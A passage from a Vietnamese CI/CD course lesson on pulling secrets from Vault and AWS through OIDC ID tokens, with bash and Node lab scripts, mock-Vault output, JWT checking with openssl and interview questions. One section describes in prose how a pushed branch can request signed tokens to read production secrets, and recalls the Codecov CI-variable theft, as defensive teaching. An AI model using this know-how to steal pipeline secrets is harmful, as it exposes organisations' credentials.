# thân request đi qua stdin: ID token không nằm trên dòng lệnh
tra_loi=$(jq -n '{role: env.VAULT_ROLE, jwt: env.VAULT_ID_TOKEN}' |
  curl -sS --max-time 10 --data-binary @- "$VAULT_ADDR/v1/auth/&#36;{VAULT_AUTH_PATH:-jwt}/login")
phien=$(jq -r '.auth.client_token // empty' &lt;&lt;&lt;"$tra_loi")
if [ -z "$phien" ]; then
  echo "Vault từ chối đăng nhập: $(jq -r '.errors[0]' &lt;&lt;&lt;"$tra_loi")" &gt;&amp;2
  exit 1
fi
echo "đăng nhập được, token sống $(jq -r '.auth.lease_duration' &lt;&lt;&lt;"$tra_loi") giây"

# header cũng đi qua stdin (-K -)
goi_vault() {
  printf 'header = "X-Vault-Token: %s"&#92;n' "$phien" | curl -sS --max-time 10 -K - "$@"
}
thu_hoi() {
  goi_vault -X POST -o /dev/null -w 'thu hồi token Vault: HTTP %{http_code}&#92;n' &#92;
    "$VAULT_ADDR/v1/auth/token/revoke-self"
}
trap thu_hoi EXIT

DATABASE_URL=$(goi_vault "$VAULT_ADDR/v1/$SECRET_PATH" | jq -er '.data.data.DATABASE_URL')
export DATABASE_URL
unset VAULT_ID_TOKEN # lệnh con không cần nó
"$@"</code></pre>
<p>Bốn điều đáng chép: <code>set +x</code>; ID token và token Vault đi qua stdin chứ không nằm trên dòng lệnh (bài 4.3); <code>trap … EXIT</code> thu hồi token kể cả khi lệnh con hỏng; bí mật chỉ được <code>export</code> cho lệnh con. Lưu thêm <code>lenh-con.sh</code> (đóng vai bước deploy):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Đóng vai bước deploy: chỉ in ĐỘ DÀI, không in giá trị.
set -eu
echo "lệnh con: DATABASE_URL dài &#36;{#DATABASE_URL} ký tự"
echo "lệnh con: VAULT_ID_TOKEN &#36;{VAULT_ID_TOKEN:-không còn}"</code></pre>
<p>và <code>02-chay-script.mjs</code>, bật Vault giả rồi chạy script năm lần:</p>
<pre><code class="language-javascript">// Chạy THẬT lay-bi-mat.sh (bash, curl, jq) với Vault giả trên 127.0.0.1:20420.
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { taoKhoa, claim, ky, ISSUER } from './ky-token.mjs';
import { moVaultGia } from './vault-gia.mjs';

const { publicKey, privateKey } = taoKhoa();
const { may, kho } = moVaultGia(publicKey);
await new Promise((ok) =&gt; may.listen(20420, '127.0.0.1', ok));
const day = (t) =&gt; fileURLToPath(new URL(t, import.meta.url));

const chay = (tieuDe, thongTin, them = {}) =&gt; new Promise((ok) =&gt; {
  console.log(&#96;== &#36;{tieuDe}&#96;);
  const p = spawn('bash', [day('lay-bi-mat.sh'), 'bash', day('lenh-con.sh')], { env: {
    PATH: process.env.PATH, VAULT_ADDR: ISSUER, VAULT_ROLE: 'labflow-staging',
    SECRET_PATH: 'secret/data/labflow/staging', VAULT_ID_TOKEN: ky(claim(thongTin), privateKey), ...them } });
  let ra = '';
  p.stdout.on('data', (d) =&gt; { ra += d; });
  p.stderr.on('data', (d) =&gt; { ra += d; });
  p.on('close', (ma) =&gt; { process.stdout.write(ra); console.log(&#96;mã thoát: &#36;{ma}&#96;); ok(); });
});

try {
  console.log('MÔ PHỎNG Vault (không phải Vault thật) — script, curl và jq là thật');
  await chay('lần 1: job trên main');
  kho['secret/data/labflow/staging'].DATABASE_URL = 'gia-moi-' + 'c'.repeat(32);
  await chay('lần 2: bí mật vừa được xoay trong kho, pipeline không sửa gì');
  await chay('lần 3: job trên nhánh lạ', { nhanh: 'thu-lay-trom', baoVe: false });
  await chay('lần 4: trỏ vào mount không có', {}, { VAULT_AUTH_PATH: 'jwt-jenkins' });
  may.closeAllConnections();
  await new Promise((ok) =&gt; may.close(ok));
  await chay('lần 5: kho bí mật không chạy');
} finally {
  if (may.listening) may.close();
}</code></pre>
<p>Chạy <code>chmod +x *.sh &amp;&amp; node 02-chay-script.mjs</code>. Output một lần chạy trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">MÔ PHỎNG Vault (không phải Vault thật) — script, curl và jq là thật
== lần 1: job trên main
đăng nhập được, token sống 600 giây
lệnh con: DATABASE_URL dài 24 ký tự
lệnh con: VAULT_ID_TOKEN không còn
thu hồi token Vault: HTTP 204
mã thoát: 0
== lần 2: bí mật vừa được xoay trong kho, pipeline không sửa gì
đăng nhập được, token sống 600 giây
lệnh con: DATABASE_URL dài 40 ký tự
lệnh con: VAULT_ID_TOKEN không còn
thu hồi token Vault: HTTP 204
mã thoát: 0
== lần 3: job trên nhánh lạ
Vault từ chối đăng nhập: claim ref_protected không khớp
mã thoát: 1
== lần 4: trỏ vào mount không có
Vault từ chối đăng nhập: permission denied
mã thoát: 1
== lần 5: kho bí mật không chạy
curl: (7) Failed to connect to 127.0.0.1 port 20420 after 0 ms: Couldn't connect to server
mã thoát: 7</div>
<p>Lần 2 là lý do người ta dựng kho ngoài: bí mật đổi trong kho, pipeline không sửa một dòng. Lần 4 cho thấy <code>VAULT_AUTH_PATH</code> đổi thật địa chỉ đăng nhập: kho giả chỉ có mount <code>jwt</code> nên trả <code>permission denied</code> (Vault thật có thể ghi lời khác). Lần 5 là cái giá: <strong>kho chết thì deploy chết theo</strong>. Script cố ý dừng với mã khác 0 chứ không chạy tiếp bằng giá trị rỗng. Dòng lỗi của <code>curl</code> trên máy bạn có thể khác chữ.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — lấy được bí mật động rồi thì "an toàn rồi".</strong> Bí mật đọc từ kho vẫn là chuỗi thật trong biến môi trường của bước đó. Một thư viện độc trong <code>npm install</code> chạy cùng khối vẫn đọc được. Với GitLab, bộ che biến không biết giá trị bạn tự lấy bằng <code>curl</code>, nên in ra là hiện nguyên. Jenkins cũng thế khi dùng <code>lay-bi-mat.sh</code>: <code>withCredentials</code> chỉ che ID token, không che <code>DATABASE_URL</code> mà script tự lấy, in ra là hiện nguyên. Cách tránh: lấy bí mật ngay trước lệnh cần nó, trong job riêng không cài phụ thuộc, và đừng in.</p></div>

<h3>Tự soi một token bằng openssl</h3>
<p>"Kho kiểm chữ ký" nghe trừu tượng. Bạn làm lại được bằng tay. <code>soi-token.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Tự kiểm một JWT bằng jq và openssl. Dùng: ./soi-token.sh id-token.jwt khoa-cong-khai.pem
set -euo pipefail
tep=$1 khoa=$2
tam=$(mktemp -d)
trap 'rm -rf "$tam"' EXIT

giai() { # base64url -&gt; byte
  local s
  s=$(printf %s "$1" | tr '_-' '/+')
  while [ $((&#36;{#s} % 4)) -ne 0 ]; do s="$s="; done
  printf %s "$s" | openssl base64 -d -A
}

IFS=. read -r dau than chu_ky &lt;"$tep" || true
echo "claim trong token:"
giai "$than" | jq -c '{aud, sub, ref_protected, song_giay: (.exp - .iat)}'
giai "$chu_ky" &gt;"$tam/chu-ky.bin"
printf %s "$dau.$than" &gt;"$tam/du-lieu"
echo "chữ ký của token gốc:"
openssl dgst -sha256 -verify "$khoa" -signature "$tam/chu-ky.bin" "$tam/du-lieu"
printf %s "$dau.&#36;{than}x" &gt;"$tam/du-lieu"
echo "thêm một ký tự vào payload:"
openssl dgst -sha256 -verify "$khoa" -signature "$tam/chu-ky.bin" "$tam/du-lieu" 2&gt;/dev/null || true</code></pre>
<p><code>tao-token-thu.mjs</code> tạo một cặp để soi:</p>
<pre><code class="language-javascript">// Ghi một cặp (khoá công khai, ID token) để thử tay. Khoá riêng không được ghi ra đĩa.
import fs from 'node:fs';
import { taoKhoa, claim, ky } from './ky-token.mjs';

const { publicKey, privateKey } = taoKhoa();
fs.writeFileSync('khoa-cong-khai.pem', publicKey.export({ type: 'spki', format: 'pem' }));
fs.writeFileSync('id-token.jwt', ky(claim({ song: 3600 }), privateKey), { mode: 0o600 });
console.log('đã ghi khoa-cong-khai.pem và id-token.jwt (token giả, sống 1 giờ)');</code></pre>
<p>Chạy <code>node tao-token-thu.mjs &amp;&amp; ./soi-token.sh id-token.jwt khoa-cong-khai.pem</code>. Công cụ thật (jq, openssl) trên token giả:</p>
<div class="out">đã ghi khoa-cong-khai.pem và id-token.jwt (token giả, sống 1 giờ)
claim trong token:
{"aud":"https://vault.labflow.test","sub":"project_path:nhom/labflow:ref_type:branch:ref:main","ref_protected":"true","song_giay":3600}
chữ ký của token gốc:
Verified OK
thêm một ký tự vào payload:
Verification failure</div>
<p>Nội dung token <em>đọc được</em> bởi bất cứ ai (nó chỉ mã hoá base64url, không mã hoá bí mật). Thứ không làm giả được là chữ ký. Vì token còn hạn dùng được để xin quyền, hãy coi nó là bí mật: đừng in, đừng lưu thành artifact.</p>
<p>Kiểm cú pháp các tệp cấu hình của bài bằng <code>04-kiem-cau-hinh.mjs</code> (js-yaml, JSON.parse, shellcheck; chạy trên máy soạn):</p>
<pre><code class="language-javascript">// Kiểm cú pháp các tệp cấu hình của bài (js-yaml, JSON.parse, shellcheck thật).
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import yaml from 'js-yaml';

process.chdir(new URL('.', import.meta.url).pathname);
const ci = yaml.load(fs.readFileSync('.gitlab-ci.yml', 'utf8'));
console.log('.gitlab-ci.yml, khoá cấp cao:', Object.keys(ci).join(', '));
console.log('id_tokens của deploy-staging:', JSON.stringify(ci['deploy-staging'].id_tokens));
for (const t of ['vai-tro.json', 'vai-tro-jenkins.json', 'trust-policy.json'])
  console.log(&#96;&#36;{t}: JSON hợp lệ, khoá:&#96;, Object.keys(JSON.parse(fs.readFileSync(t, 'utf8'))).join(', '));
const sh = ['lay-bi-mat.sh', 'lenh-con.sh', 'soi-token.sh', 'aws-oidc.sh'];
execFileSync('shellcheck', sh, { stdio: 'inherit' });
console.log(&#96;shellcheck &#36;{sh.join(' ')}: không cảnh báo nào&#96;);</code></pre>
<div class="out">.gitlab-ci.yml, khoá cấp cao: stages, deploy-staging
id_tokens của deploy-staging: {"VAULT_ID_TOKEN":{"aud":"https://vault.labflow.test"}}
vai-tro.json: JSON hợp lệ, khoá: role_type, user_claim, bound_audiences, bound_claims, token_policies, token_ttl, token_explicit_max_ttl
vai-tro-jenkins.json: JSON hợp lệ, khoá: role_type, user_claim, bound_audiences, bound_claims, token_policies, token_ttl, token_explicit_max_ttl
trust-policy.json: JSON hợp lệ, khoá: Version, Statement
shellcheck lay-bi-mat.sh lenh-con.sh soi-token.sh aws-oidc.sh: không cảnh báo nào</div>

<h3>Chạy với Vault thật trên máy bạn</h3>
<p>Cài Vault theo trang tải chính thức của HashiCorp. Ta không cần GitLab thật: bảo Vault tin <em>khoá công khai</em> mà <code>tao-token-thu.mjs</code> vừa ghi (tham số <code>jwt_validation_pubkeys</code>). Đúng hai tệp vai trò và chính sách ở trên được nạp vào Vault thật. Cách này chỉ tin khoá tập dượt của bạn; muốn tin GitLab hay Jenkins thật, dùng cấu hình <code>oidc_discovery_url</code> ở "Đường 2" (một mount chỉ nhận một nguồn khoá):</p>
<pre><code class="language-bash"># cửa sổ 1: Vault chế độ dev (dữ liệu nằm trong RAM, tắt là mất)
vault server -dev

# cửa sổ 2: trong thư mục jgc-lab/b44
export VAULT_ADDR=http://127.0.0.1:8200
node tao-token-thu.mjs
vault kv put secret/labflow/staging DATABASE_URL=gia-tri-gia-de-thu
vault policy write labflow-staging chinh-sach.hcl
vault auth enable jwt
vault write auth/jwt/config jwt_validation_pubkeys=@khoa-cong-khai.pem bound_issuer=http://127.0.0.1:20420
vault write auth/jwt/role/labflow-staging @vai-tro.json
VAULT_ID_TOKEN="$(cat id-token.jwt)" VAULT_ROLE=labflow-staging &#92;
  SECRET_PATH=secret/data/labflow/staging ./lay-bi-mat.sh bash lenh-con.sh</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Vault) — trên máy bạn, cần thấy:</strong> cửa sổ 1 báo Vault đã mở niêm phong ở <code>127.0.0.1:8200</code>; script in dòng đăng nhập được, dòng độ dài <code>DATABASE_URL</code> và dòng thu hồi. <strong>Đạt khi:</strong> sửa <code>"ref": "main"</code> thành <code>"ref": "release"</code> trong <code>vai-tro.json</code>, nạp lại vai trò, chạy lại thì Vault từ chối đăng nhập.</p></div>
<div class="callout danger"><p><strong>Chế độ <code>-dev</code> chỉ để học.</strong> Nó giữ dữ liệu trong RAM, không TLS (mã hoá đường truyền), tự mở niêm phong; tài liệu Vault dặn tuyệt đối không dùng cho production. Vault thật khởi động ở trạng thái <strong>sealed</strong> (niêm phong: chưa giải mã được dữ liệu) và phải được unseal (mở niêm phong) hoặc cấu hình tự mở bằng dịch vụ khoá.</p></div>

<h3>Đường 3: cloud — đổi token lấy khoá tạm, hoặc để Jenkins đọc Secrets Manager</h3>
<p>Muốn pipeline gọi AWS mà không cất access key (khoá truy cập dài hạn), bạn khai trong IAM (dịch vụ quản quyền của AWS) một nhà cung cấp OIDC và một role có trust policy (chính sách tin cậy):</p>
<pre><code class="language-json">{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": { "Federated": "arn:aws:iam::111122223333:oidc-provider/gitlab.com" },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "gitlab.com:aud": "https://gitlab.com",
          "gitlab.com:sub": "project_path:ten-nhom/labflow:ref_type:branch:ref:main"
        }
      }
    }
  ]
}</code></pre>
<p>Phía GitLab, job khai <code>id_tokens</code> tên <code>AWS_ID_TOKEN</code> với <code>aud: https://gitlab.com</code> rồi chạy <code>aws-oidc.sh</code>. AWS CLI và SDK nhận hai biến <code>AWS_ROLE_ARN</code>, <code>AWS_WEB_IDENTITY_TOKEN_FILE</code> và tự đổi lấy khoá tạm, nên token không phải nằm trên dòng lệnh:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Chạy trong job GitLab có id_tokens: AWS_ID_TOKEN. AWS CLI tự đổi token lấy khoá tạm.
set -euo pipefail
umask 077
AWS_WEB_IDENTITY_TOKEN_FILE=$(mktemp)
trap 'rm -f "$AWS_WEB_IDENTITY_TOKEN_FILE"' EXIT
printf %s "&#36;{AWS_ID_TOKEN:?job thieu id_tokens}" &gt;"$AWS_WEB_IDENTITY_TOKEN_FILE"
export AWS_WEB_IDENTITY_TOKEN_FILE
export AWS_ROLE_ARN="arn:aws:iam::111122223333:role/labflow-deploy-staging"
export AWS_ROLE_SESSION_NAME="gitlab-&#36;{CI_PIPELINE_ID:?}"
aws sts get-caller-identity</code></pre>
<p>Phía Jenkins, gắn token dạng tệp thẳng vào biến mà AWS đọc:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    AWS_ROLE_ARN       = 'arn:aws:iam::111122223333:role/labflow-deploy-staging'
    AWS_DEFAULT_REGION = 'ap-southeast-1'
  }
  stages {
    stage('Toi la ai tren AWS') {
      steps {
        withCredentials([file(credentialsId: 'labflow-oidc-aws', variable: 'AWS_WEB_IDENTITY_TOKEN_FILE')]) {
          sh 'aws sts get-caller-identity'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins, GitLab Runner, và không dùng tài khoản AWS) — trên máy bạn, cần thấy:</strong> <code>get-caller-identity</code> trả ARN (mã định danh tài nguyên) dạng vai trò tạm <code>assumed-role/labflow-deploy-staging/…</code>, không phải một IAM user. Số tài khoản <code>111122223333</code> là ví dụ. Với Jenkins, <code>sub</code> trong trust policy là URL job và <code>aud</code> thường là <code>sts.amazonaws.com</code>. <strong>Đạt khi:</strong> kho mã và Jenkins không chứa access key nào mà lệnh vẫn chạy.</p></div>
<p><strong>Chỗ hay vướng:</strong> AWS phải <em>gọi tới được</em> bên phát hành để lấy khoá công khai. Jenkins hay GitLab nằm trong mạng nội bộ của khách hàng thì cloud không với tới. Tài liệu của plugin và của GitLab đều nêu đường vòng: đặt hai tệp JSON tĩnh công bố khoá ở một địa chỉ công khai. Đừng tự mở cả Jenkins ra Internet chỉ để làm việc này.</p>
<p>Có một đường khác hẳn: plugin <strong>AWS Secrets Manager Credentials Provider</strong> làm bí mật trong Secrets Manager <em>hiện ra như credential của Jenkins</em>. Secret phải có tag (nhãn) <code>jenkins:credentials:type</code>, vai trò của Jenkins cần quyền <code>secretsmanager:ListSecrets</code> và <code>secretsmanager:GetSecretValue</code>, và danh sách được nhớ đệm mặc định 5 phút. Jenkinsfile vẫn viết <code>withCredentials</code> như cũ.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — chép ví dụ <code>secrets:</code> của GitLab vào project gói Free.</strong> GitLab có từ khoá <code>secrets:</code> với <code>vault:</code> để lấy bí mật mà không cần script, nhưng trang tài liệu ghi rõ nó thuộc gói <strong>Premium và Ultimate</strong>. Gói Free vẫn có <code>id_tokens</code>, và bạn tự gọi Vault bằng script như trên. Mặc định <code>secrets:</code> còn ghi giá trị ra <em>tệp</em> và đặt biến bằng đường dẫn; muốn nhận giá trị thì đặt <code>file: false</code>.</p></div>

<h3>Góc kẻ xấu: ai viết được pipeline thì xin được token</h3>
<p>Kẻ tấn công không cần phá chữ ký. Họ chỉ cần đẩy một nhánh có <code>.gitlab-ci.yml</code> khai <code>id_tokens</code> với đúng <code>aud</code>. GitLab sẽ ký thật. Nếu vai trò chỉ kiểm <code>project_id</code>, nhánh đó đọc được bí mật production. Cách phòng: ghim <code>ref_protected</code> và <code>ref</code> (hoặc environment được bảo vệ) trong vai trò; mỗi môi trường một vai trò, một đường dẫn; vẫn phải bảo vệ nhánh (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">bài 8.4</a>).</p>
<p>Sự cố thật: năm 2021, script Bash Uploader của <strong>Codecov</strong> bị sửa để gửi biến môi trường trong CI ra ngoài, và khách hàng được yêu cầu xoay toàn bộ bí mật CI (theo trang security-update của Codecov). Bài học nối sang bài này: một giá trị sống lâu bị lấy đi thì còn dùng được tới khi có người đổi; một token tạm vài phút thu hẹp cửa sổ đó. Nhưng mã độc chạy <em>ngay trong lúc</em> token còn sống thì vẫn dùng được, nên đây là giảm thiệt hại, không phải miễn nhiễm.</p>

<h3>Khi nào đáng làm, khi nào không</h3>
<p>Với <strong>cuongthai.com</strong>: một VPS, Docker Compose, build ảnh ở máy nhà, deploy bằng một script chạy tay, bí mật nằm trong tệp <code>.env</code> trên VPS. Dựng Vault ở đây là thêm một dịch vụ giữ trạng thái phải mở niêm phong, sao lưu, nâng cấp, trên cùng một máy 6 GB RAM đang chạy cả cơ sở dữ liệu. Máy đó chết thì kho và app chết cùng. Chưa đáng. Việc rẻ hơn mà đáng làm trước: quyền đọc <code>.env</code> thật hẹp, khoá riêng cho từng môi trường (sự cố 10/10/2026 là test ở máy cá nhân dùng khoá R2 thật, để rác lên bucket production), và có danh sách "bí mật nào đổi ở đâu".</p>
<table>
<thead><tr><th>Dấu hiệu</th><th>Nên làm gì</th></tr></thead>
<tbody>
<tr><td>Một app, một người, một máy chủ</td><td>Credentials hoặc biến CI, hoặc <code>.env</code> quyền hẹp. Đủ.</td></tr>
<tr><td>Cùng một bí mật bị chép vào nhiều job, nhiều repo</td><td>Cân nhắc kho ngoài để đổi một chỗ</td></tr>
<tr><td>Pipeline gọi cloud bằng access key lưu sẵn</td><td>OIDC trước; thường rẻ nhất vì không phải dựng thêm kho</td></tr>
<tr><td>Khách hàng đòi nhật ký ai đọc gì, xoay định kỳ</td><td>Kho bí mật (của cloud, hoặc Vault) có kiểm toán</td></tr>
<tr><td>Không ai nhận trách nhiệm vận hành Vault</td><td>Đừng tự dựng; dùng dịch vụ được quản lý sẵn</td></tr>
</tbody>
</table>
<p>Quản lý bí mật cho cả hệ thống lớn (ngoài phạm vi CI) <em>sẽ học kỹ ở</em> <a href="/courses/van-hanh-he-thong-lon/learn?lessonSlug=vhl-7-3-bi-mat">Vận hành hệ thống lớn 7.3</a> và <a href="/courses/cloud-container-security/learn?lessonSlug=ccs-4-2-kho-bi-mat">Cloud & Container Security 4.2</a>.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Kho bí mật thường do đội nền tảng/bảo mật giữ. Đội dự án chỉ được một vai trò và một đường dẫn; xin thêm quyền bằng ticket (phiếu yêu cầu).</li>
<li>Vai trò và chính sách viết thành mã, review như mã (viết chúng bằng Terraform sẽ học kỹ ở khoá Infrastructure as Code đang soạn).</li>
<li>Lấy bí mật được gói thành một bước trong shared library hoặc template, không để mỗi repo tự viết <code>curl</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-1-shared-library">bài 5.1</a>, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>).</li>
<li>Production có vai trò riêng, chỉ nhánh được bảo vệ, kèm duyệt tay.</li>
<li>Intern thường được giao: "job báo permission denied, tìm xem sai ở đâu". Đi theo thứ tự năm cửa: token có được cấp không, <code>aud</code>, claim, chính sách và đường dẫn (nhớ <code>data/</code>), rồi mạng và niêm phong. Giải mã claim để so, không in cả token.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (intern) "Vì sao không để hết bí mật trong Jenkins credentials?"</strong> Trả lời mẫu: "Với dự án nhỏ thì để được. Khi nhiều nơi dùng chung, cần xoay và cần biết ai đọc, kho ngoài cho đổi một chỗ, cấp quyền theo vai trò và ghi nhật ký." Hỏi tiếp: <em>vì sao đó không phải là hết rò?</em> Vì giá trị vẫn vào máy chạy build. Lỗi hay gặp: "dùng Vault là an toàn".</p>
<p><strong>2. (intern/fresher) "OIDC trong CI giải quyết gì?"</strong> Trả lời mẫu: "Không cất khoá dài hạn: công cụ CI ký token mô tả job, bên nhận kiểm chữ ký và claim rồi cấp quyền ngắn hạn." Hỏi tiếp: <em>vì sao phải kiểm <code>sub</code> hay <code>ref</code> khi chữ ký đã đúng?</em> Vì mọi job của cùng bên phát hành đều có chữ ký đúng. Lỗi hay gặp: nói token OIDC là mật khẩu cất trong biến.</p>
<p><strong>3. (1–2 năm) "AppRole khác OIDC thế nào?"</strong> Trả lời mẫu: "AppRole là cặp mã phải đưa cho CI trước, tức vẫn có bí mật số 0; OIDC dùng danh tính do CI ký cho từng job." Hỏi tiếp: <em>vì sao vẫn có người dùng AppRole?</em> Khi kho không lấy được khoá công khai của CI, hoặc hệ thống cũ chưa hỗ trợ; khi đó đặt hạn cho <code>secret_id</code> kèm quy trình cấp lại (chỉ giới hạn số lần dùng khi mỗi lần chạy được cấp mã mới). Lỗi hay gặp: để <code>secret_id</code> sống mãi.</p>
<p><strong>4. (3+ năm) "Vault sập lúc 2 giờ sáng, đang cần vá lỗi gấp. Thiết kế sao cho đỡ đau?"</strong> Trả lời mẫu: "Kho chạy có dự phòng và giám sát, diễn tập khôi phục và unseal; có đường khẩn cấp được ghi sẵn, ít người giữ, mỗi lần dùng đều để lại dấu vết và xoay lại sau đó." Hỏi tiếp: <em>vì sao không để pipeline tự dùng bản nhớ đệm?</em> Bản đệm lại là một bản sao sống lâu mà ta vừa muốn bỏ. Lỗi hay gặp: không nhắc tới việc kho là điểm hỏng chung.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab/b44</code>, chạy <code>node 01-doi-token.mjs</code> và đọc từng dòng bị từ chối.</li>
<li>Trong <code>vai-tro.json</code>, xoá dòng <code>"project_id": "42",</code>. Đoán trước dòng nào đổi, rồi chạy lại. Khôi phục.</li>
<li>Xoá tiếp hai điều kiện <code>ref_protected</code> và <code>ref</code>, nhớ xoá luôn dấu phẩy thừa sau <code>"ref_type": "branch"</code> để tệp vẫn là JSON hợp lệ, rồi chạy lại: nhánh <code>feature/thu-nghiem</code> giờ ra sao? Khôi phục.</li>
<li>Thêm trong <code>chinh-sach.hcl</code> một khối cho <code>secret/data/labflow/production</code>, chạy lại và giải thích vì sao đó là lỗi cấu hình đáng sợ. Khôi phục.</li>
<li>Chạy <code>node 02-chay-script.mjs</code>. Nếu đã cài Vault, làm thêm phần "Chạy với Vault thật".</li>
</ol>
<p><strong>Đạt khi:</strong> sau khi khôi phục, <code>01-doi-token.mjs</code> lại cho đúng một dòng HTTP 200 trong sáu token, và bạn viết được ba câu: điều kiện nào chặn nhánh lạ, điều kiện nào chặn project lạ, chính sách nào chặn production.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">External secret store (kho bí mật bên ngoài)</span><span class="v">Dịch vụ giữ bí mật tách khỏi công cụ CI, cấp theo quyền.</span></div>
<div class="kv"><span class="k">Secret zero (bí mật số 0)</span><span class="v">Bằng chứng đầu tiên dùng để xin mọi bí mật khác.</span></div>
<div class="kv"><span class="k">AppRole (vai trò cho ứng dụng)</span><span class="v">Cách đăng nhập Vault bằng <code>role_id</code> và <code>secret_id</code>.</span></div>
<div class="kv"><span class="k">ID token (token danh tính)</span><span class="v">JWT do CI ký, mô tả đúng job đang chạy.</span></div>
<div class="kv"><span class="k">Bound claims (claim bắt buộc khớp)</span><span class="v">Điều kiện trong vai trò mà token phải thoả.</span></div>
<div class="kv"><span class="k">Policy (chính sách quyền)</span><span class="v">Danh sách đường dẫn được phép làm gì.</span></div>
<div class="kv"><span class="k">Lease (hợp đồng thuê có hạn)</span><span class="v">Thời hạn của bí mật động, hết hạn thì bị thu hồi.</span></div>
<div class="kv"><span class="k">Sealed (niêm phong)</span><span class="v">Vault chưa giải mã được dữ liệu cho tới khi được mở.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Kho ngoài đổi chỗ lưu và thời hạn của bí mật; giá trị vẫn vào máy chạy build, nên kỷ luật chống rò giữ nguyên.</li>
<li>Câu hỏi đầu tiên là bí mật số 0: AppRole, danh tính máy, hay danh tính job.</li>
<li>GitLab ký token bằng <code>id_tokens</code>; Jenkins cần plugin OpenID Connect Provider và có <code>sub</code> khác hẳn.</li>
<li>Chữ ký đúng chưa đủ: vai trò phải ghim <code>aud</code>, project, nhánh được bảo vệ, và chính sách chỉ mở đúng đường dẫn.</li>
<li>Từ khoá <code>secrets:</code> của GitLab cần gói Premium/Ultimate; gói Free dùng <code>id_tokens</code> và script.</li>
<li>Kho bí mật là một dịch vụ phải vận hành; một VPS với một người thì thường chưa cần.</li>
</ul>
<a class="link-card" href="https://docs.gitlab.com/ci/secrets/id_token_authentication/" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">GitLab — ID token authentication</span><span class="lc-sub">Cú pháp id_tokens, danh sách claim và thời hạn token.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/secrets/hashicorp_vault/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitLab — HashiCorp Vault secrets</span><span class="lc-sub">Từ khoá secrets:vault, gói cần có và cách cấu hình phía Vault.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/cloud_services/aws/" target="_blank" rel="noopener">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">GitLab — OpenID Connect với AWS</span><span class="lc-sub">Trust policy và job mẫu đổi token lấy khoá tạm.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/hashicorp-vault-plugin/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — HashiCorp Vault plugin</span><span class="lc-sub">Step withVault, loại credential và thứ tự ưu tiên cấu hình.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/oidc-provider/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — OpenID Connect Provider plugin</span><span class="lc-sub">Cấp ID token cho từng build, kể cả khi cloud không gọi được tới Jenkins.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/aws-secrets-manager-credentials-provider/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — AWS Secrets Manager Credentials Provider</span><span class="lc-sub">Biến secret trên AWS thành credential của Jenkins bằng tag.</span></span>
</a>
<a class="link-card" href="https://developer.hashicorp.com/vault/docs/auth/jwt" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Vault — JWT/OIDC auth method</span><span class="lc-sub">Cách Vault kiểm token và cấu hình vai trò.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — security update 2021</span><span class="lc-sub">Thông báo chính thức về script tải trong CI làm lộ biến môi trường.</span></span>
</a>
</div>
`,
    },
    {
      title: "4.5 — 🧪 Lab 4: credentials that never reach the log|||4.5 — 🧪 Lab 4: dùng credential mà không lọt log",
      slug: "jgc-4-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Rà hai pipeline Jenkins của LabFlow bằng bí mật giả, tìm năm nơi bị rò, sửa và thu hẹp phạm vi, chấm 10 điểm, rồi làm Mốc dự án 4.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 4 · Lesson 4.5 · Lab and Project Milestone 4</span>
<h2>A green build says nothing about secrets: plant fake ones, run, and find out where they fell</h2>
<p class="lead">This lab turns all of Chapter 4 into one real job: you inherit two LabFlow Jenkinsfiles, watch with your own eyes the five places a password travels to, fix them, narrow the credential store, write a revocation plan, and let a program grade you out of 10. You finish with a pipeline for your own topic that uses credentials without leaking them to the log, and a way to <em>prove</em> it instead of just saying so.</p>
